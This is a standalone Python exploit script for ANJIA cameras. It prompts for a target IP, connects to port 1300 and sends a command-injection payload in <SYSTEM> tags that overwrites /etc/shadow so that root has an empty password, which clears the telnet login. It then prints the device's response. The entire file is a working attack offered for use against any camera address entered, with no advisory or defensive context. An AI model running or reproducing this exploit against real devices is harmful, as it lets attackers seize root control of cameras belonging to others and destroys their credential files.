# =====================================
# ANJIA Clear Telnet Password
# =====================================
import socket

CAMERA_PORT = 1300
TIMEOUT = 5

# =====================================

PAYLOAD = b'<SYSTEM>echo "root::18622:0:99999:7:::" > /etc/shadow</SYSTEM>'

# =====================================

print("=" * 45)
print("       ANJIA CAMERA CLEAR TELNET PASSWORD")
print("=" * 45)

CAMERA_IP = input("\nEnter camera IP Address: ").strip()

if not CAMERA_IP:
    print("[!] Invalid IP address.")
    exit()

print(f"\nTarget: {CAMERA_IP}:{CAMERA_PORT}")
# print(f"Payload: {PAYLOAD!r}")
print("-" * 45)

try:
    print("[>] Connecting to camera...")

    with socket.create_connection(
        (CAMERA_IP, CAMERA_PORT),
        timeout=TIMEOUT
    ) as sock:

        sock.settimeout(TIMEOUT)

        print("[>] Sending predefined payload...")
        sock.sendall(PAYLOAD)

        print("[+] DONE - Payload sent successfully!")

        response = bytearray()

        while True:
            try:
                data = sock.recv(4096)
                if not data:
                    break
                response.extend(data)
            except socket.timeout:
                break

        print("\n========== RESPONSE ==========")

        if response:
            print("[<] Raw:", repr(bytes(response)))
            print("[<] Decoded:")
            print(response.decode("utf-8", errors="replace"))
        else:
            print("[!] No response received.")

        print("==============================")

except ConnectionRefusedError:
    print("[!] Camera refused the connection.")

except socket.timeout:
    print("[!] Connection timed out.")

except OSError as e:
    print(f"[!] Network error: {e}")

print("\nFinished.")
